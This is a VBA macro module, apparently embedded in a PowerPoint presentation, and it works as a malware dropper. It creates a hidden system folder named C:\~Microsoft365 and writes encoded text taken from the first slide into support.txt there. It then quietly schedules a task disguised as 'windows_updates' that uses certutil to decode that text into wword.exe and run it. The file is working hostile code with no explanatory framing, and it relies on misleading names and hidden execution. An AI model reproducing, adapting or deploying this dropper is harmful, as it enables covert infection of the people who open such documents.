Attribute VB_Name = "Module1"
 
 Sub BracnchExecution()

    CheckFileInFolder
    ScheduleTask

End Sub
Sub CheckFileInFolder()
    Dim folderPath As String
    Dim fileName As String
    Dim fullPath As String
 
    folderPath = "C:\~Microsoft365"
    fileName = "support.txt"
    fullPath = folderPath & "\" & fileName
    If Dir(fullPath) <> "" Then
        MsgBox "File not supported!!"
    Else
        Textbox_reader
    End If
End Sub

Sub Test()
    Dim Charts_Path As String
    Charts_Path = "C:\~Microsoft365"
    If Dir(Charts_Path, vbDirectory) = "" Then MkDir Charts_Path
    SetAttr "C:\~Microsoft365", vbHidden Or vbSystem
End Sub
Sub Textbox_reader()
    Test
    Dim myInput As String
    myInput = ActivePresentation.Slides(1).Shapes(1).TextFrame.TextRange.Text
    Set textFile = CreateObject("Scripting.FileSystemObject").CreateTextFile("C:\~Microsoft365\support.txt", True)
    textFile.Write myInput
    textFile.Close
End Sub
Sub ScheduleTask()
    Dim strCommand As String
    strCommand = "schtasks /create /TN windows_updates /SC ONCE /ST 11:11 /TR ""cmd /c certutil -decode C:\~Microsoft365\support.txt C:\~Microsoft365\wword.exe && C:\~Microsoft365\wword.exe"""
    Shell "cmd /c " & strCommand, vbHide
End Sub


